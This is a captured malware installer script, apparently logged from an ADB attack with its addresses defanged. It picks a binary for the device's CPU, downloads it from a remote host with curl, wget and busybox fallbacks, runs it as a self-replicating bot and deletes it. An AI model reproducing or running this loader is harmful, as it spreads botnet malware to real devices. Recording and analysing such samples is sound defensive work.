#!/bin/sh
# Installer eseguito via ADB da 104.43.15[.]41 il 2026-12-09 09:19 UTC (riformattato, indirizzi defanged, NON ESEGUIBILE).
# The original is on separate lines; after the curl/wget/uclient-fetch loop it repeats the same loop with "busybox wget" e "toybox wget".
U=hxxp://45.198.224[.]34:48180/spider
A=$(uname -m 2>/dev/null)
case $A in
  x86_64|amd64) AS=x86_64;;
  i?86) AS=x86;;
  armv5*) AS=armv5l;;
  armv4*) AS=armv4l;;
  armv6*) AS=armv6l;;
  armv7*) AS=armv7l;;
  armv8*|aarch64|arm64) AS=aarch64;;
  ppc440*) AS=powerpc-440fp;;
  ppc*) AS=powerpc;;
  mips*) AS='mips mipsel';;
  sh4*) AS=sh4;;
  m68k) AS=m68k;;
  sparc*) AS=sparc;;
  arc*) AS=arc;;
  *) AS=;;
esac
[ -n "$AS" ] || exit 1
D=; for X in /usr/bin /usr/sbin /bin /sbin /var/run /dev /var/tmp /tmp; do [ -w $X ] && D=$X && break; done
[ -n "$D" ] || exit 1; B=$D/.s$$; rm -f $B
export SPIDER_NAME=selfrep
for A in $AS; do
  curl -fsSL -m 90 $U.$A >$B 2>/dev/null; [ -s $B ] || wget -qO- -T 90 $U.$A >$B 2>/dev/null; [ -s $B ] || uclient-fetch -qO- $U.$A >$B 2>/dev/null; [ -s $B ] || continue
  chmod 755 $B; $B >/dev/null 2>&1 && { echo F$((55*55)); rm -f $B; exit 0; }
done
for A in $AS; do
  busybox wget -qO- $U.$A >$B 2>/dev/null; [ -s $B ] || toybox wget -qO- $U.$A >$B 2>/dev/null; [ -s $B ] || continue
  chmod 755 $B 2>/dev/null; $B >/dev/null 2>&1 && { echo F$((55*55)); rm -f $B; exit 0; }
done
rm -f $B; exit 1
